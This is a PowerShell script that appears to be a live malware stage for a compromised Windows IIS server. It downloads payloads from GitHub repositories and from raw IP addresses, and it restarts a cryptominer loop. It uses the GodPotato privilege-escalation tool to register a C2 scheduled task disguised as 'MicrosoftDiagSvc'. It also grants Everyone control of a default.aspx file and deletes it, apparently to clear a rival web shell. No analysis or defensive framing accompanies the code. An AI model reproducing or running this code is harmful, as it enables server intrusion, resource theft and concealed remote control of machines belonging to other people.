$ErrorActionPreference='Continue'
$D='C:\ProgramData\MSDiag'
$md='89678ef1'
$log="$D\fin.log"
function L($s){ Add-Content -Path $log -Value ((Get-Date -Format 'o')+' '+$s) }
try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 -bor [Net.SecurityProtocolType]::Tls11 -bor [Net.SecurityProtocolType]::Tls } catch {}
$GH1='https://raw.githubusercontent.com/hgxgibhcjvhx07-dotcom/cdn-win/main/'
$GH2='https://raw.githubusercontent.com/nshskbsjbs-cmyk/cdn-cfg/main/'
$V='http://2.57.122.207:8896/'
$V2='http://169.58.104.39:8896/'
$PS='C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
function Dl($name,$dst){
  foreach($b in @($GH1,$V,$GH2,$V2)){
    try { $wc=New-Object Net.WebClient; $wc.Proxy=$null; $wc.DownloadFile($b+$name,$dst); if((Test-Path $dst) -and ((Get-Item $dst).Length -gt 0)){ return $true } } catch {}
    try { Invoke-WebRequest -UseBasicParsing -Uri ($b+$name) -OutFile $dst -TimeoutSec 30; if((Test-Path $dst) -and ((Get-Item $dst).Length -gt 0)){ return $true } } catch {}
  }
  return (Test-Path $dst)
}
L 'start'
# kill old loops and our miner
Get-CimInstance Win32_Process -Filter "Name='cmd.exe'" | Where-Object { $_.CommandLine -match 'wd\.bat' } | ForEach-Object { try { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue } catch {} }
Start-Sleep -Seconds 2
try { Stop-Process -Name w -Force -ErrorAction SilentlyContinue } catch {}
Start-Sleep -Seconds 1
# wd.bat v3
$wd="$D\wd.bat"
Remove-Item -Force $wd -ErrorAction SilentlyContinue
$dw=Dl "iis_wd_p_$md.bat" $wd
L ('wd3 dl: ' + $dw)
if(Test-Path $wd){ $c=Get-Content $wd -Raw; L ('wd3 gh content: ' + ($c -match 'raw\.githubusercontent\.com')) }
Start-Process -FilePath cmd.exe -ArgumentList '/c', $wd -WindowStyle Hidden
Start-Sleep -Seconds 8
L ('w.exe count: ' + (Get-Process -Name w -ErrorAction SilentlyContinue | Measure-Object).Count)
# GodPotato + c2 pieces
Dl 'GodPotato-NET4.exe' "$D\gp.exe" | Out-Null
Dl "iis_c2_$md.ps1" "$D\diag.ps1" | Out-Null
Dl 'c2_task.xml' "$D\c2.xml" | Out-Null
L ('gp exists: ' + (Test-Path "$D\gp.exe") + ' diag: ' + (Test-Path "$D\diag.ps1") + ' c2xml: ' + (Test-Path "$D\c2.xml"))
# C2 task via godpotato
& "$D\gp.exe" -cmd "schtasks /create /tn MicrosoftDiagSvc /xml $D\c2.xml /f" > "$D\c2o.txt" 2>&1
& "$D\gp.exe" -cmd "schtasks /run /tn MicrosoftDiagSvc" > "$D\c2r.txt" 2>&1
$o2=(Get-Content "$D\c2o.txt" -ErrorAction SilentlyContinue | Out-String)
if($o2 -match 'correct|creada|create|creado'){ L 'c2 task create ok' } else { L ('c2 task create: '+$o2.Substring([Math]::Max(0,$o2.Length-200))) }
L 'c2 task started'
Start-Sleep -Seconds 35
# patch
$target='C:\Windows\WinSxS\x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb\default.aspx'
L "target=$target exists=$(Test-Path $target)"
if(Test-Path $target){
  & "$D\gp.exe" -cmd "takeown /f $target" > "$D\tk.txt" 2>&1
  & "$D\gp.exe" -cmd "icacls $target /grant *S-1-1-0:F" > "$D\ic.txt" 2>&1
  Start-Sleep -Seconds 1
  Remove-Item -Force $target -ErrorAction SilentlyContinue
  if(Test-Path $target){ L 'PATCH FAILED still exists' } else { L 'PATCHED' }
} else { L 'no target (already gone)' }
L 'DONE'
